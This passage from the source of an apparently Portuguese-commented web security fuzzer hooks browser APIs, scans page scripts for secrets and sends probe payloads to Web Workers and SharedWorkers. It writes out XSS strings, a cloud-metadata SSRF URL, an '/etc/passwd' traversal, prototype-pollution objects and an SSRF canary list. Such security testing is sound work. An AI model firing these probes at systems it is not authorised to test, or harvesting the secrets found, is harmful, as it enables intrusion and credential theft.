              emitHit('insertAdjacentHTML', text, { position: pos });
              return origIAH.call(this, pos, text);
            };
          }

          ['write', 'writeln'].forEach(m => {
            const orig = Document.prototype[m];
            if (!orig) return;
            Document.prototype[m] = function(...args) {
              emitHit(`document.${m}`, args.join(''), {});
              return orig.apply(this, args);
            };
          });

          const evalDesc = Object.getOwnPropertyDescriptor(window, 'eval') ||
                           Object.getOwnPropertyDescriptor(globalThis, 'eval');
          if (evalDesc?.value) {
            const origEval = evalDesc.value;
            try {
              Object.defineProperty(window, 'eval', {
                configurable: true, writable: true,
                value(code) { emitHit('eval', code, {}); return origEval.call(this, code); },
              });
            } catch { /* alguns browsers protegem eval */ }
          }

          ['setTimeout', 'setInterval'].forEach(fn => {
            const orig = window[fn];
            if (!orig) return;
            window[fn] = function(handler, delay, ...args) {
              if (typeof handler === 'string') emitHit(fn, handler, { delay });
              return orig.call(window, handler, delay, ...args);
            };
          });

          const srcdocDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'srcdoc');
          if (srcdocDesc?.set) {
            const origSet = srcdocDesc.set;
            Object.defineProperty(HTMLIFrameElement.prototype, 'srcdoc', {
              configurable: true, enumerable: srcdocDesc.enumerable, get: srcdocDesc.get,
              set(v) { emitHit('iframe.srcdoc', v, {}); return origSet.call(this, v); },
            });
          }
        })();

        // ── fetch / XHR SSRF Hooks ──────────────────────────────────────────
        // Monitora se um valor controlável pelo fuzzer é usado como URL de requisição.
        // Emite [BW_SSRF_HIT] via console.warn quando a URL contém a assinatura do
        // fuzzer (__BW_FUZZ_SIG__) ou um canary SSRF estático (IPs de metadata, localhost).
        (function installSsrfHooks() {
          const SSRF_CANARIES = [
            '169.254.169.254',      // AWS/GCP/Azure IMDS
            'metadata.google.internal',
            '100.100.100.200',      // Alibaba Cloud IMDS
            'fd00:ec2::254',        // AWS IPv6 IMDS
            '192.168.0.',           // RFC1918 class C
            '10.0.0.',              // RFC1918 class A
            '172.16.',              // RFC1918 class B
            'localhost',
            '127.0.0.1',
            '0.0.0.0',
            '::1',
            'file://',
            'gopher://',
            'dict://',
          ];

          const isSsrfUrl = url => {
            if (!url || typeof url !== 'string') return { hit: false };
            if (window.__BW_FUZZ_SIG__ && url.includes(window.__BW_FUZZ_SIG__))
              return { hit: true, type: 'fuzz-signature' };
            for (const c of SSRF_CANARIES)
              if (url.toLowerCase().includes(c))
                return { hit: true, type: `canary:${c}` };
            return { hit: false };
          };

          const emitSsrf = (method, url, api) => {
            const check = isSsrfUrl(url);
            if (!check.hit) return;
            let preview;
            try { preview = url.substring(0, 120); } catch { preview = '[non-stringifiable]'; }
            const hit = { method, url_preview: preview, canary_type: check.type, api, timestamp: Date.now() };
            try { console.warn('[BW_SSRF_HIT] ' + JSON.stringify(hit)); } catch {}
          };

          // fetch hook
          const _origFetch = window.fetch;
          if (_origFetch) {
            window.fetch = function(input, init) {
              try {
                const url = typeof input === 'string' ? input
                          : input instanceof Request ? input.url : String(input);
                emitSsrf(init?.method || 'GET', url, 'fetch');
              } catch { /* hook não deve quebrar o fluxo */ }
              return _origFetch.call(this, input, init);
            };
          }

          // XMLHttpRequest hook
          const _origOpen = XMLHttpRequest.prototype.open;
          if (_origOpen) {
            XMLHttpRequest.prototype.open = function(method, url, ...rest) {
              try { emitSsrf(method, String(url), 'XHR'); } catch { /* idem */ }
              return _origOpen.call(this, method, url, ...rest);
            };
          }
        })();
      }); // fim evaluateOnNewDocument

      this._log('Navigating to target...', 'cyan', `${icons.arrow} `);
      await page.goto(this.url, { waitUntil: 'networkidle2', timeout: this.options.timeout });

      this._log(`Aguardando ${this.options.waitTime}ms para workers inicializarem...`, 'yellow', `${icons.time} `);
      await this.sleep(this.options.waitTime);

      // Coleta estado dos hooks
      const info = await page.evaluate(() => ({
        workers:           window.__DETECTED_WORKERS__   || [],
        serviceWorkers:    window.__SERVICE_WORKERS__    || [],
        sharedWorkers:     window.__SHARED_WORKERS__     || [],
        messageChannels:   window.__MESSAGE_CHANNELS__   || [],
        broadcastChannels: window.__BROADCAST_CHANNELS__ || [],
        postMessageLog:    window.__POSTMESSAGE_LOG__    || [],
        swFetchLog:        window.__SW_FETCH_LOG__       || [],
        blobWorkersMap:    Array.from((window.__BLOB_WORKERS__ || new Map()).entries())
                             .map(([url, data]) => ({ url, ...data })),
      }));

      this.results.workers.active      = info.workers;
      this.results.service_workers     = info.serviceWorkers;
      this.results.shared_workers      = info.sharedWorkers;
      this.results.message_channels    = info.messageChannels;
      this.results.broadcast_channels  = info.broadcastChannels;
      this.results.postmessage_log     = info.postMessageLog;
      this.results.workers.blob        = info.blobWorkersMap;

      // Log do inventário
      const wc = info.workers.length;
      const bc = info.broadcastChannels.length;
      this._log(`Workers detectados: ${wc} web  ${info.sharedWorkers.length} shared  ${info.serviceWorkers.length} SW  ${info.blobWorkersMap.length} blob`, 'cyan', `${icons.worker} `);
      if (bc > 0) this._log(`BroadcastChannels: ${bc} (${info.broadcastChannels.map(b => `"${b.name}"`).join(', ')})`, 'cyan', `${icons.globe} `);

      // Secret scan em blob workers
      for (const bw of info.blobWorkersMap) {
        if (bw.content) {
          const secrets = this.scanSecrets(bw.content, `blob-worker`);
          if (secrets.length) {
            this.results.secret_findings.push(...secrets);
            this._log(`Secrets em blob worker: ${secrets.length}`, 'red', `  ${icons.star} `);
          }
          // Feature 7: seguir importScripts referenciados dentro do blob
          const importUrls = this._extractImportScriptUrls(bw.content, this.url);
          if (importUrls.length > 0) {
            this._log(`importScripts em blob: ${importUrls.length} URL(s) a escanear`, 'cyan', `  ${icons.scan} `);
            for (const iUrl of importUrls) {
              try {
                const res = await fetch(iUrl);
                if (!res.ok) continue;
                const code = await res.text();
                const iSecrets = this.scanSecrets(code, basename(iUrl) || iUrl);
                if (iSecrets.length) {
                  this.results.secret_findings.push(...iSecrets);
                  this._log(`  [${iSecrets.length} secret(s)] importScripts → ${basename(iUrl)}`, 'red', `    ${icons.star} `);
                  for (const s of iSecrets)
                    this._log(`    [${s.severity}] ${s.name} → ${s.redacted_value}`, 'red', `      🔑 `);
                }
              } catch { /* script inacessível — ignora */ }
            }
          }
        }
      }

      // Extrai mensagens observadas para fuzzing estrutural contextual.
      // Passamos os objetos completos (não só as chaves) para que o gerador
      // de payloads possa reconstruir o envelope estrutural correto de cada
      // mensagem e injetar probes nas folhas sem destruir a estrutura raiz.
      const observedMessages = info.postMessageLog
        .filter(m => m.data && typeof m.data === 'object' && !Array.isArray(m.data))
        .map(m => m.data);

      // Fuzzing ativo
      await this.executeActiveFuzzing(page, observedMessages);

      // Scan estático de scripts (apenas para secret scanner — sem AST/taint)
      await this._scanScriptsForSecrets(page);

    } finally {
      await browser.close();
    }
  }

  // ============================================================================
  // SECRET SCAN EM SCRIPTS DA PÁGINA
  // Cobre scripts externos (fetch) e scripts inline (textContent).
  // Sem AST, sem taint — apenas regex de credenciais.
  // ============================================================================
  async _scanScriptsForSecrets(page) {
    // ── Scripts inline ────────────────────────────────────────────────────────
    // Chaves hardcoded aparecem com frequência em builds de desenvolvimento e
    // em configurações inicializadas diretamente no HTML. script[src] ignora tudo isso.
    let inlineScripts = [];
    try {
      inlineScripts = await page.evaluate(() =>
        Array.from(document.querySelectorAll('script:not([src])'))
          .map(s => s.textContent?.trim())
          .filter(t => t && t.length >= 20)
      );
    } catch { /* ignora falha de avaliação */ }

    if (inlineScripts.length > 0) {
      this._log(`Secret scan em ${inlineScripts.length} script(s) inline...`, 'cyan', `${icons.scan} `);
      inlineScripts.forEach((code, idx) => {
        const secrets = this.scanSecrets(code, `inline-script-${idx + 1}`);
        if (secrets.length) {
          this.results.secret_findings.push(...secrets);
          this._log(`  [${secrets.length} secret(s)] inline-script-${idx + 1}`, 'red', `  ${icons.star} `);
          for (const s of secrets)
            this._log(`    [${s.severity}] ${s.name} → ${s.redacted_value}`, 'red', `      🔑 `);
        }
      });
    }

    // ── Scripts externos ──────────────────────────────────────────────────────
    let scriptUrls = [];
    try {
      scriptUrls = await page.evaluate(() =>
        Array.from(document.querySelectorAll('script[src]'))
          .map(s => s.src)
          .filter(Boolean)
      );
    } catch { return; }

    if (scriptUrls.length === 0) return;

    this._log(`Secret scan em ${scriptUrls.length} script(s) externos...`, 'cyan', `${icons.scan} `);
    for (const url of scriptUrls) {
      try {
        const res  = await fetch(url);
        if (!res.ok) continue;
        const code = await res.text();
        const secrets = this.scanSecrets(code, basename(url));
        if (secrets.length) {
          this.results.secret_findings.push(...secrets);
          this._log(`  [${secrets.length} secret(s)] ${basename(url)}`, 'red', `  ${icons.star} `);
          for (const s of secrets)
            this._log(`    [${s.severity}] ${s.name} → ${s.redacted_value}`, 'red', `      🔑 `);
        }
      } catch { /* script inacessível — ignora */ }
    }
  }

  // ============================================================================
  // FUZZING ATIVO
  // Envia payloads a workers e BroadcastChannels.
  // Reporta apenas exceções reais (crash) e ecos com assinatura confirmada.
  // ============================================================================
  async executeActiveFuzzing(page, observedMessages = []) {
    this._log('═'.repeat(80), 'yellow');
    this._log('FUZZING ATIVO', 'bright', `${icons.scan} `);
    this._log('═'.repeat(80), 'yellow');

    const workerCount = await page.evaluate(() =>
      window.__ACTIVE_WORKER_INSTANCES__ ? window.__ACTIVE_WORKER_INSTANCES__.length : 0
    );

    // Gera assinatura única desta sessão
    const fuzzSig = `bw_pwned_${Date.now().toString(36)}_${Math.random().toString(36).slice(2, 8)}`;
    await page.evaluate(sig => { window.__BW_FUZZ_SIG__ = sig; }, fuzzSig);
    this._log(`Assinatura: ${fuzzSig}`, 'dim', `  ${icons.arrow} `);

    // Regista o domínio canary RSI no Set monitorado pelo CDP listener.
    // Qualquer requisição de rede que saia com este domínio — do Worker, do SW,
    // ou de qualquer contexto — confirma que um input controlável chegou a uma
    // chamada de rede (fetch, importScripts, XMLHttpRequest) dentro do Worker.
    const rsiCanaryDomain = `bw-rsi-${fuzzSig}.invalid`;
    if (this._rsiCanaryUrls) this._rsiCanaryUrls.add(rsiCanaryDomain);

    // Payloads genéricos
    const genericPayloads = [
      { name: 'Null',             value: null },
      { name: 'Empty Object',     value: {} },
      { name: 'Empty Array',      value: [] },
      { name: 'Malformed JSON',   value: '{"action": "test", ' },
      { name: 'Boundary Number',  value: 99999999999 },
      { name: 'Proto Pollution',  value: { __proto__: { polluted: true } } },
      { name: 'XSS String',       value: `<img src=x onerror='/*${fuzzSig}*/'>` },
      { name: 'Oversized String', value: 'A'.repeat(100_000) },
      { name: 'Unicode Bomb',     value: '\u0000'.repeat(1000) },
      { name: 'DOM XSS Probe',    value: `<img src=x onerror='/*${fuzzSig}*/'>` },
    ];

    // ── Gerador de payloads contextuais com mutação estrutural ────────────────
    //
    // PROBLEMA QUE RESOLVE:
    //   Workers com handlers rígidos (ex: switch(msg.type)) descartam qualquer
    //   mensagem que não possua a propriedade de controlo esperada na raiz.
    //   O gerador anterior criava { [field]: fuzzSig } — uma chave plana sem
    //   o envelope estrutural, nunca alcançando o sink vulnerável.
    //
    // ESTRATÉGIA:
    //   1. Deduplica as mensagens observadas por "estrutura canónica" (forma do
    //      objeto sem os valores — ex: {type:string, payload:{url:string}}).
    //   2. Para cada estrutura única, gera mutações que PRESERVAM o envelope
    //      e injetam o probe apenas nas folhas que aceitam strings.
    //   3. Gera também variantes de elevação (ex: payload nulo, type ausente,
    //      __proto__ enxertado no payload) para cobrir erros de validação
    //      que só aparecem quando a estrutura raiz é válida.
    //
    // CRITÉRIO DE CORTE (filosofia BadWorker):
    //   Só gera payloads estruturalmente plausíveis com base em mensagens
    //   REALMENTE observadas em runtime — não heurísticas de tipo-pattern.

    const contextualPayloads = [];

    if (observedMessages.length > 0) {
      // ── Utilitários internos ────────────────────────────────────────────────

      // Calcula a "assinatura de forma" de um objeto para deduplicar estruturas.
      // Ex: { type: 'LOAD', payload: { url: 'x' } } → 'type:S|payload.url:S'
      const shapeOf = (obj, prefix = '') => {
        if (obj === null || obj === undefined) return `${prefix}:N`;
        const t = typeof obj;
        if (t !== 'object') return `${prefix}:${t[0].toUpperCase()}`;
        if (Array.isArray(obj)) return `${prefix}:[${obj.length > 0 ? shapeOf(obj[0], '0') : ''}]`;
        return Object.keys(obj).sort()
          .map(k => shapeOf(obj[k], prefix ? `${prefix}.${k}` : k))
          .join('|');
      };

      // Clona profundamente um objeto (plain-safe, sem referências cruzadas).
      const deepClone = obj => {
        try { return JSON.parse(JSON.stringify(obj)); } catch { return obj; }
      };

      // Enumera todos os caminhos de folha do objeto que são strings ou números
      // — candidatos a injeção de probe sem alterar a estrutura de controlo.
      const leafPaths = (obj, path = []) => {
        const paths = [];
        if (obj === null || typeof obj !== 'object') return paths;
        for (const [k, v] of Object.entries(obj)) {
          const cur = [...path, k];
          if (v !== null && typeof v === 'object' && !Array.isArray(v)) {
            paths.push(...leafPaths(v, cur));
          } else if (typeof v === 'string' || typeof v === 'number') {
            paths.push(cur);
          }
        }
        return paths;
      };

      // Atribui um valor num caminho aninhado de forma não-destrutiva.
      const setPath = (obj, pathArr, value) => {
        const clone = deepClone(obj);
        let cursor = clone;
        for (let i = 0; i < pathArr.length - 1; i++) {
          if (cursor[pathArr[i]] === null || typeof cursor[pathArr[i]] !== 'object')
            cursor[pathArr[i]] = {};
          cursor = cursor[pathArr[i]];
        }
        cursor[pathArr[pathArr.length - 1]] = value;
        return clone;
      };

      // ── Deduplicação por forma estrutural ───────────────────────────────────
      const seenShapes = new Map(); // shape → primeira mensagem representativa
      for (const msg of observedMessages) {
        const shape = shapeOf(msg);
        if (!seenShapes.has(shape)) seenShapes.set(shape, msg);
      }

      this._log(
        `Fuzzing estrutural: ${observedMessages.length} mensagem(s) → ${seenShapes.size} estrutura(s) única(s)`,
        'cyan', `  ${icons.arrow} `
      );

      // Probes a injetar em cada folha de string
      const leafProbes = [
        { tag: 'xss',        val: sig => `<img src=x onerror='/*${sig}*/'/>` },
        { tag: 'sig',        val: sig => sig },
        { tag: 'ssrf',       val: ()  => 'http://169.254.169.254/' },
        { tag: 'path-trav',  val: ()  => '../../../etc/passwd' },
        { tag: 'js-proto',   val: ()  => '__proto__' },
        { tag: 'js-url',     val: ()  => 'javascript:alert(1)' },
        // ── URL Injection (RSI) ────────────────────────────────────────────────
        // Se o Worker usar este valor como URL de fetch/importScripts, o CDP
        // captura a requisição de rede via _rsiCanaryUrls/_rsiCanaryHits.
        // O domínio é resolvido em _checkWorkerUrlInjection após o loop de fuzzing.
        { tag: 'url-inject', val: sig => `https://bw-rsi-${sig}.invalid/probe.js` },
      ];

      for (const [shape, template] of seenShapes) {
        const leaves = leafPaths(template);
        const shortShape = shape.length > 60 ? shape.slice(0, 57) + '…' : shape;

        if (leaves.length === 0) {
          // Objeto sem folhas de string (ex: { type: 'PING' } sem payload):
          // injeta probe diretamente na raiz para cobrir handlers que não têm payload.
          for (const probe of leafProbes) {
            contextualPayloads.push({
              name: `struct[${shortShape}] root-probe:${probe.tag}`,
              value: { ...deepClone(template), __bw_probe__: probe.val(fuzzSig) },
            });
          }
          continue;
        }

        // Para cada folha, gera um payload por probe (envelope intacto, só a folha muda)
        for (const leafPath of leaves) {
          const leafKey = leafPath.join('.');
          // Sanitiza o leafKey para uso seguro em URL path: substitui pontos por '__'
          // e remove caracteres que não são letras, números, hífen ou underscore.
          const leafKeySafe = leafKey.replace(/\./g, '__').replace(/[^a-zA-Z0-9_\-]/g, '_');
          for (const probe of leafProbes) {
            // Para o probe url-inject, passamos também leafKeySafe para encodificar
            // no path da URL canary — permite correlação reversa no CDP listener.
            const probeVal = probe.tag === 'url-inject'
              ? `https://bw-rsi-${fuzzSig}.invalid/f/${leafKeySafe}.js`
              : probe.val(fuzzSig);
            contextualPayloads.push({
              name:            `struct[${shortShape}] ${leafKey}:${probe.tag}`,
              value:           setPath(template, leafPath, probeVal),
              // Metadados para correlação RSI — usados em _checkWorkerUrlInjection
              _rsi_leaf_key:   probe.tag === 'url-inject' ? leafKey   : undefined,
              _rsi_leaf_safe:  probe.tag === 'url-inject' ? leafKeySafe : undefined,
              _rsi_template:   probe.tag === 'url-inject' ? template  : undefined,
              _rsi_leaf_path:  probe.tag === 'url-inject' ? leafPath  : undefined,
            });
          }
        }

        // ── Variantes de stress estrutural ─────────────────────────────────────
        // Testa validadores frágeis que só falham quando a estrutura raiz está
        // correcta mas um campo esperado tem um valor inesperado.

        // 1. Payload nulo — ex: { type: 'LOAD_DATA', payload: null }
        if ('payload' in template) {
          contextualPayloads.push({
            name: `struct[${shortShape}] payload:null`,
            value: setPath(deepClone(template), ['payload'], null),
          });
        }

        // 2. __proto__ enxertado no payload — Prototype Pollution via envelope real
        if ('payload' in template && template.payload && typeof template.payload === 'object') {
          const withProto = deepClone(template);
          try { withProto.payload['__proto__'] = { polluted: true, isAdmin: true }; } catch { /* ignora */ }
          contextualPayloads.push({ name: `struct[${shortShape}] payload.__proto__`, value: withProto });
        }

        // 3. type ausente — testa se o worker falha graciosamente sem a chave de controlo
        if ('type' in template) {
          const noType = deepClone(template);
          delete noType.type;
          contextualPayloads.push({ name: `struct[${shortShape}] type:omitted`, value: noType });
        }

        // 4. type com valor de XSS — alguns workers reflectem o type em logs/UI
        if ('type' in template) {
          contextualPayloads.push({
            name: `struct[${shortShape}] type:xss`,
            value: setPath(deepClone(template), ['type'], `<img src=x onerror='/*${fuzzSig}*/'>`),
          });
        }
      }

      this._log(`  ${contextualPayloads.length} payload(s) estrutural(is) gerado(s)`, 'dim', `  ${icons.arrow} `);
    }

    const allPayloads  = [...genericPayloads, ...contextualPayloads];
    const fuzzTimeout  = this.options.fuzzTimeout;

    // ── Fuzzing de Workers ──────────────────────────────────────────────────
    if (workerCount === 0) {
      this._log('Nenhum Worker ativo para fuzzing.', 'yellow', `${icons.warning} `);
    } else {
      this._log(`${workerCount} Worker(s) — ${allPayloads.length} payload(s) cada`, 'cyan', `  ${icons.worker} `);

      const crashMap = new Map();

      workerLoop:
      for (let i = 0; i < workerCount; i++) {
        for (const payload of allPayloads) {
          let result;
          try {
            result = await page.evaluate(async (idx, val, timeout) => {
              return new Promise(resolve => {
                const worker = window.__ACTIVE_WORKER_INSTANCES__[idx];
                if (!worker) return resolve({ ok: false, error: 'missing' });
                let err = null;
                const handler = e => { err = { message: e.message, filename: e.filename, lineno: e.lineno }; };
                worker.addEventListener('error', handler);
                try { worker.postMessage(val); } catch (e) { err = { message: `Serialization: ${e.message}` }; }
                setTimeout(() => {
                  worker.removeEventListener('error', handler);
                  resolve(err ? { ok: false, error: err } : { ok: true });
                }, timeout);
              });
            }, i, payload.value, fuzzTimeout);
          } catch (evalErr) {
            // "Execution context was destroyed" — a página navegou durante o fuzzing.
            // Isso é o próprio sinal de um XSS de redirecionamento bem-sucedido.
            // Registamos a situação e abortamos o loop deste alvo graciosamente.
            const msg = evalErr?.message ?? String(evalErr);
            const isNavigation = /context.*destroyed|Target closed|Session closed|detached/i.test(msg);
            this._log(
              isNavigation
                ? `Contexto destruído durante fuzzing (possível redirecionamento por XSS) — abortando loop`
                : `page.evaluate falhou: ${msg}`,
              'yellow', `  ${icons.warning} `
            );
            break workerLoop;
          }

          if (!result.ok) {
            const dedupKey = `${i}:${result.error?.message ?? 'unknown'}`;

            if (crashMap.has(dedupKey)) {
              crashMap.get(dedupKey).triggering_payloads.push(payload.name);
              this._log(`  Crash [Worker #${i}] ${payload.name} → mesmo erro, acumulado`, 'yellow', `    ${icons.arrow} `);
            } else {
              const finding = {
                id:                 'WORKER-CRASH',
                title:              `Worker #${i} crash — "${result.error?.message ?? 'unknown error'}"`,
                severity:           'MEDIUM',
                cvss:               5.0,
                cwe:                'CWE-755',
                owasp:              'A04:2021 – Insecure Design',
                description:        `Worker #${i} lançou exceção não tratada. Múltiplos payloads podem ativar o mesmo handler frágil.`,
                error:              result.error,
                triggering_payloads: [payload.name],
                worker_index:       i,
                exploitable:        true,
                proof:              'Exceção capturada em runtime durante fuzzing ativo',
              };
              crashMap.set(dedupKey, finding);
              this.results.worker_crashes.push(finding);
              this._log(`  Crash [Worker #${i}] ${payload.name}: ${result.error?.message}`, 'red', `    ${icons.vuln} `);
            }
          }
        }
      }
    }

    // ── Prototype Pollution check ───────────────────────────────────────────
    await this._checkPrototypePollution(page);

    // ── SharedWorker fuzzing ────────────────────────────────────────────────
    await this._fuzzSharedWorkers(page, allPayloads, fuzzSig, fuzzTimeout);

    // ── BroadcastChannel fuzzing ────────────────────────────────────────────
    await this._fuzzBroadcastChannels(page, allPayloads, fuzzSig, fuzzTimeout);

    // ── Cache poisoning check ───────────────────────────────────────────────
    await this._checkCachePoisoning(page, fuzzSig);

    // ── SW Fetch Hijacking ──────────────────────────────────────────────────
    await this._fuzzServiceWorkerFetchHijack(page, fuzzSig, fuzzTimeout);

    // ── Worker URL Injection (RSI) — análise dos hits CDP acumulados ────────
    await this._checkWorkerUrlInjection(page, fuzzSig, rsiCanaryDomain);

    console.log('');
  }

  // ============================================================================
  // WORKER URL INJECTION CHECKER (Remote Script Injection via CDP)
  //
  // Modelo de ameaça:
  //   Um Worker recebe via postMessage um valor que usa internamente como URL
  //   de fetch(), XMLHttpRequest, ou importScripts(). Se o valor for controlável
  //   pelo atacante, ele pode redirecionar chamadas de rede do Worker para um
  //   servidor externo — exfiltrando dados, injetando scripts, ou encadeando
  //   com SSRF interno dependendo do ambiente.
  //
  // Por que usar CDP e não hook de página:
  //   O Worker corre num thread isolado (WorkerGlobalScope). Hooks injetados via
  //   evaluateOnNewDocument só cobrem o documento principal. A única forma de
  //   capturar fetch/XHR/importScripts originados dentro do Worker é o CDP
  //   Network Interception, que opera abaixo de qualquer isolamento JS.
  //
  // Protocolo de confirmação:
  //   1. Antes do fuzzing, registamos `bw-rsi-<fuzzSig>.invalid` em _rsiCanaryUrls.
  //   2. O gerador estrutural (Fix C) inclui { tag: 'url-inject' } no leafProbes,
  //      injetando `https://bw-rsi-<fuzzSig>.invalid/probe.js` em cada folha.
  //   3. O CDP listener acumula hits em _rsiCanaryHits durante todo o fuzzing.
  //   4. Este método lê os hits acumulados, deduplica por payload-name e emite
  //      findings confirmados com a URL capturada como prova.
  //   5. Limpa o canary do Set para não poluir sessões seguintes na fila.
  // ============================================================================
  async _checkWorkerUrlInjection(page, fuzzSig, rsiCanaryDomain) {
    // Limpa o canary — sessão deste alvo encerrada independentemente do resultado
    if (this._rsiCanaryUrls) this._rsiCanaryUrls.delete(rsiCanaryDomain);

    const rawHits = this._rsiCanaryHits ? [...this._rsiCanaryHits] : [];
    if (rawHits.length === 0) {
      this._log('Nenhum Worker URL Injection confirmado.', 'green', `  ${icons.safe} `);
      return;
    }

    this._log('─'.repeat(80), 'yellow');
    this._log(`WORKER URL INJECTION (RSI) — ${rawHits.length} hit(s) CDP confirmado(s)`, 'bright', `  ${icons.bomb} `);

    // O CDP listener armazena hits como JSON.stringify({ url, leafKeySafe }).
    // Desserializa aqui para recuperar os dois campos.
    const parsedHits = rawHits.map(raw => {
      try {
        const obj = JSON.parse(raw);
        return { url: obj.url ?? raw, leafKeySafe: obj.leafKeySafe ?? null };
      } catch {
        // Hit armazenado como URL pura (formato legado) — compatibilidade
        return { url: raw, leafKeySafe: null };
      }
    });

    // Deduplicação por URL capturada — múltiplos payloads podem acionar o mesmo worker
    const seen = new Set();
    for (const { url: capturedUrl, leafKeySafe } of parsedHits) {
      if (seen.has(capturedUrl)) continue;
      seen.add(capturedUrl);

      // Descodifica leafKeySafe → leafKey legível (__ → .)
      const leafKey = leafKeySafe ? leafKeySafe.replace(/__/g, '.') : null;

      // Exibe URL truncada nos logs
      let displayUrl;
      try { displayUrl = new URL(capturedUrl).href.substring(0, 120); }
      catch { displayUrl = capturedUrl.substring(0, 120); }

      // Tenta recuperar o payload estrutural original que originou este hit,
      // para incluir no finding e no PoC como injection_payload.
      // Procura no allPayloads (via closures de contextualPayloads) pelo leafKey.
      // Como allPayloads não está acessível aqui, o finding armazena os metadados
      // mínimos necessários — o PoC usa a reconstrução por regex na URL canary.
      const finding = {
        id:               'WORKER-URL-INJECTION',
        title:            leafKey
          ? `Worker URL Injection — campo "${leafKey}" usado como URL de fetch no Worker`
          : `Worker URL Injection — fetch para domínio canary após payload estrutural`,
        severity:         'CRITICAL',
        cvss:             9.1,
        cwe:              'CWE-918',
        owasp:            'A10:2021 – Server-Side Request Forgery',
        description:      [
          leafKey
            ? `O campo "${leafKey}" de uma mensagem postMessage foi usado pelo Worker como URL de uma chamada de rede.`
            : 'Um Web Worker utilizou um valor injectado via postMessage como URL de uma chamada de rede.',
          `O CDP capturou a requisição para o domínio canary "${rsiCanaryDomain}"`,
          'durante o fuzzing estrutural — prova runtime de que o input controla o fluxo de rede do Worker.',
          'Um atacante com acesso à página pode forçar o Worker a carregar scripts arbitrários,',
          'exfiltrar dados ou encadear com SSRF interno.',
        ].join(' '),
        canary_domain:      rsiCanaryDomain,
        cdp_captured_url:   displayUrl,
        injected_leaf_key:  leafKey,
        fuzz_sig:           fuzzSig,
        // injection_payload é preenchido com um template que o PoC pode usar directamente
        injection_payload:  leafKey
          ? (() => {
              try {
                // Reconstrói um payload mínimo com o campo vulnerável preenchido
                const obj = {};
                const parts = leafKey.split('.');
                let cursor = obj;
                for (let i = 0; i < parts.length - 1; i++) {
                  cursor[parts[i]] = {};
                  cursor = cursor[parts[i]];
                }
                cursor[parts[parts.length - 1]] = `https://bw-rsi-${fuzzSig}.invalid/f/${leafKeySafe}.js`;
                return obj;
              } catch { return null; }
            })()
          : null,
        exploitable:        true,
        proof:              `CDP capturou requisição de rede para "${displayUrl}"${leafKey ? ` — campo vulnerável: "${leafKey}"` : ''} — originada dentro do Worker thread após fuzzing estrutural`,
        remediation:        [
          leafKey ? `Validar o campo "${leafKey}" antes de qualquer uso como URL.` : '',
          'Implementar allowlist de domínios permitidos no Worker antes de qualquer chamada de rede.',
          'Usar Content-Security-Policy com connect-src e worker-src restritivos.',
          'Preferir identificadores opacos (IDs de recursos) em vez de URLs completas em mensagens.',
        ].filter(Boolean).join(' | '),
      };

      this.results.worker_url_injection_confirmed.push(finding);
      this._log(
        `  [CRITICAL] ${leafKey ? `campo="${leafKey}" → ` : ''}${displayUrl}`,
        'red', `    ${icons.arrow} `
      );
    }

    // Limpa os hits — evita reprocessamento em reinvocações dentro da mesma sessão
    this._rsiCanaryHits.clear();
  }

  // ============================================================================
  // HELPER — verifica se o contexto Puppeteer ainda está vivo
  // Retorna false se a página navegou ou foi destruída (race condition B).
  // Usado antes de cada fase de fuzzing para evitar exceções fatais que
  // encerrariam o scan de todos os alvos restantes na fila.
  // ============================================================================
  async _isPageAlive(page) {
    try {
      await page.evaluate(() => true);
      return true;
    } catch (e) {
      const msg = e?.message ?? String(e);
      return !/context.*destroyed|Target closed|Session closed|detached/i.test(msg);
    }
  }

  // ============================================================================
  // SHAREDWORKER FUZZER
  // Comunica via port.postMessage() — superfície diferente dos WebWorkers.
  // Reporta: crash (port error), eco de assinatura via port.onmessage.
  // ============================================================================
  async _fuzzSharedWorkers(page, payloads, fuzzSig, fuzzTimeout) {
    if (!await this._isPageAlive(page)) {
      this._log('SharedWorker fuzzing ignorado — contexto da página destruído', 'yellow', `  ${icons.warning} `);
      return;
    }
    const swCount = await page.evaluate(() =>
      window.__ACTIVE_SHARED_WORKER_INSTANCES__ ? window.__ACTIVE_SHARED_WORKER_INSTANCES__.length : 0
    );
    if (swCount === 0) return;

    this._log('─'.repeat(80), 'yellow');
    this._log(`SHAREDWORKER FUZZING — ${swCount} instância(s)`, 'bright', `  ${icons.worker} `);

    const crashMap = new Map();

    for (let i = 0; i < swCount; i++) {
      for (const payload of payloads) {
        const result = await page.evaluate(async (idx, val, timeout, sig) => {
          return new Promise(resolve => {
            const sw = window.__ACTIVE_SHARED_WORKER_INSTANCES__[idx];
            if (!sw?.port) return resolve({ ok: false, error: { message: 'missing port' } });

            let err  = null;
            let echo = null;

            const onError = e => {
              err = { message: e.message || String(e), filename: e.filename, lineno: e.lineno };
            };
            const onMsg = e => {
              try {
                const data = JSON.stringify(e.data);
                if (sig && data.includes(sig)) echo = { data: e.data };
              } catch { /* ignora não-serializáveis */ }
            };

            sw.port.addEventListener('messageerror', onError);
            sw.port.addEventListener('message', onMsg);
            sw.addEventListener?.('error', onError); // alguns browsers expõem no próprio SW

            try { sw.port.postMessage(val); }
            catch (e) { err = { message: `Serialization: ${e.message}` }; }

            setTimeout(() => {
              sw.port.removeEventListener('messageerror', onError);
              sw.port.removeEventListener('message', onMsg);
              sw.removeEventListener?.('error', onError);
              if (err)  return resolve({ ok: false, error: err });
              if (echo) return resolve({ ok: true, echo });
              resolve({ ok: true, echo: null });
            }, timeout);
          });
        }, i, payload.value, fuzzTimeout, fuzzSig);

        // ── Crash ────────────────────────────────────────────────────────────
        if (!result.ok) {
          const dedupKey = `sw${i}:${result.error?.message ?? 'unknown'}`;
          if (crashMap.has(dedupKey)) {
            crashMap.get(dedupKey).triggering_payloads.push(payload.name);
            this._log(`  Crash [SW #${i}] ${payload.name} → mesmo erro, acumulado`, 'yellow', `    ${icons.arrow} `);
          } else {
            const finding = {
              id:                  'SHARED-WORKER-CRASH',
              title:               `SharedWorker #${i} crash — "${result.error?.message ?? 'unknown error'}"`,
              severity:            'MEDIUM',
              cvss:                5.0,
              cwe:                 'CWE-755',
              owasp:               'A04:2021 – Insecure Design',
              description:         `SharedWorker #${i} lançou exceção não tratada via port.postMessage().`,
              error:               result.error,
              triggering_payloads: [payload.name],
              worker_index:        i,
              exploitable:         true,
              proof:               'Exceção capturada em runtime durante fuzzing ativo de SharedWorker',
            };
            crashMap.set(dedupKey, finding);
            this.results.shared_worker_crashes.push(finding);
            this._log(`  Crash [SW #${i}] ${payload.name}: ${result.error?.message}`, 'red', `    ${icons.vuln} `);
          }
        }

